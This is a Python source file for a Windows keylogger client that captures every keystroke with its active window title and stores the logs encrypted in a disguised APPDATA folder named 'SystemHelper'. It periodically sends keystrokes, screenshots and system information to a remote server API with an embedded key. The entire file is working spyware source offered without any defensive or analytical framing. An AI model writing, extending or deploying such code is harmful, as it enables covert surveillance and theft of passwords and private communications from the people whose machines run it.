import os
import sys
import time
import json
import socket
import requests
import platform
import threading
from datetime import datetime
from pynput import keyboard
from encryptor import encrypt_data
from collector import collect_system_info, get_clipboard, take_screenshot
import win32gui
import win32process

class ProfessionalKeylogger:
    def __init__(self, server_url, api_key, client_id=None):
        self.server_url = server_url.rstrip('/')
        self.api_key = api_key
        self.client_id = client_id or self.generate_client_id()
        self.log_buffer = []
        self.buffer_lock = threading.Lock()
        self.running = True
        self.send_interval = 60  # seconds
        self.last_send = time.time()
        self.current_window = None
        
        # Data directories
        self.data_dir = os.path.join(os.environ['APPDATA'], 'SystemHelper')
        os.makedirs(self.data_dir, exist_ok=True)
        
        # Log file (encrypted)
        self.log_file = os.path.join(self.data_dir, 'logs.enc')
        
    def generate_client_id(self):
        """Generate unique client ID"""
        import hashlib
        machine_id = f"{platform.node()}_{os.environ['COMPUTERNAME']}"
        return hashlib.md5(machine_id.encode()).hexdigest()
    
    def get_active_window(self):
        """Get current active window title"""
        try:
            hwnd = win32gui.GetForegroundWindow()
            _, pid = win32process.GetWindowThreadProcessId(hwnd)
            window_title = win32gui.GetWindowText(hwnd)
            return f"{window_title} [PID:{pid}]"
        except:
            return "Unknown"
    
    def on_key_press(self, key):
        """Callback for key presses"""
        try:
            timestamp = datetime.now().isoformat()
            self.current_window = self.get_active_window()
            
            # Format key
            try:
                key_char = key.char
            except AttributeError:
                key_char = str(key)
            
            # Special key formatting
            if key == keyboard.Key.space:
                key_char = ' '
            elif key == keyboard.Key.enter:
                key_char = '\n'
            elif key == keyboard.Key.tab:
                key_char = '\t'
            elif key == keyboard.Key.backspace:
                key_char = '[BACKSPACE]'
            
            log_entry = {
                'timestamp': timestamp,
                'key': key_char,
                'window': self.current_window,
                'type': 'keypress'
            }
            
            with self.buffer_lock:
                self.log_buffer.append(log_entry)
            
            # Also write to local encrypted file
            self.write_to_file(log_entry)
            
        except Exception as e:
            print(f"Error logging key: {e}")
    
    def write_to_file(self, entry):
        """Write encrypted log entry to file"""
        try:
            encrypted = encrypt_data(json.dumps(entry))
            with open(self.log_file, 'ab') as f:
                f.write(encrypted + b'\n')
        except:
            pass
    
    def send_keystrokes(self):
        """Send buffered keystrokes to server"""
        if not self.log_buffer:
            return
        
        with self.buffer_lock:
            buffer_copy = self.log_buffer.copy()
            self.log_buffer.clear()
        
        # Prepare data
        data = {
            'client_id': self.client_id,
            'keystrokes': encrypt_data(json.dumps(buffer_copy)).hex(),
            'window_title': self.current_window,
            'encrypted': True,
            'timestamp': datetime.now().isoformat(),
            'count': len(buffer_copy)
        }
        
        try:
            response = requests.post(
                f"{self.server_url}/api/client/keystrokes",
                headers={'X-API-Key': self.api_key},
                json=data,
                timeout=10
            )
            if response.status_code == 200:
                print(f"Sent {len(buffer_copy)} keystrokes")
            else:
                # Re-add to buffer if failed
                with self.buffer_lock:
                    self.log_buffer = buffer_copy + self.log_buffer
        except Exception as e:
            print(f"Send failed: {e}")
            # Re-add to buffer
            with self.buffer_lock:
                self.log_buffer = buffer_copy + self.log_buffer
    
    def register_client(self):
        """Register with server"""
        system_info = collect_system_info()
        system_info['client_id'] = self.client_id
        
        try:
            response = requests.post(
                f"{self.server_url}/api/client/register",
                headers={'X-API-Key': self.api_key},
                json=system_info,
                timeout=10
            )
            if response.status_code == 200:
                data = response.json()
                self.send_interval = data.get('interval', 60)
                print(f"Registered with server, send interval: {self.send_interval}s")
                return True
        except Exception as e:
            print(f"Registration failed: {e}")
        return False
    
    def send_screenshot(self):
        """Capture and send screenshot"""
        try:
            screenshot = take_screenshot()
            if screenshot:
                data = {
                    'client_id': self.client_id,
                    'image': screenshot
                }
                requests.post(
                    f"{self.server_url}/api/client/screenshot",
                    headers={'X-API-Key': self.api_key},
                    json=data,
                    timeout=30
                )
        except Exception as e:
            print(f"Screenshot send failed: {e}")
    
    def heartbeat(self):
        """Periodic tasks"""
        while self.running:
            try:
                current_time = time.time()
                
                # Send keystrokes periodically
                if current_time - self.last_send >= self.send_interval:
                    self.send_keystrokes()
                    self.last_send = current_time
                
                # Send screenshot every 5 minutes
                if int(current_time) % 300 < 5:  # Every 5 minutes
                    self.send_screenshot()
                
                # Update registration every hour
                if int(current_time) % 3600 < 5:
                    self.register_client()
                
            except Exception as e:
                print(f"Heartbeat error: {e}")
            
            time.sleep(5)
    
    def run(self):
        """Main execution"""
        print(f"Starting keylogger - Client ID: {self.client_id}")
        
        # Register with server
        self.register_client()
        
        # Start heartbeat thread
        heartbeat_thread = threading.Thread(target=self.heartbeat)
        heartbeat_thread.daemon = True
        heartbeat_thread.start()
        
        # Start keyboard listener
        with keyboard.Listener(on_press=self.on_key_press) as listener:
            listener.join()
    
    def stop(self):
        """Stop the keylogger"""
        self.running = False
        self.send_keystrokes()  # Final send

if __name__ == "__main__":
    # Configuration
    SERVER_URL = "http://localhost:5000"
    API_KEY = "14e1a86c90a34b7293204959fb72eea8"
    
    keylogger = ProfessionalKeylogger(SERVER_URL, API_KEY)
    
    try:
        keylogger.run()
    except KeyboardInterrupt:
        keylogger.stop()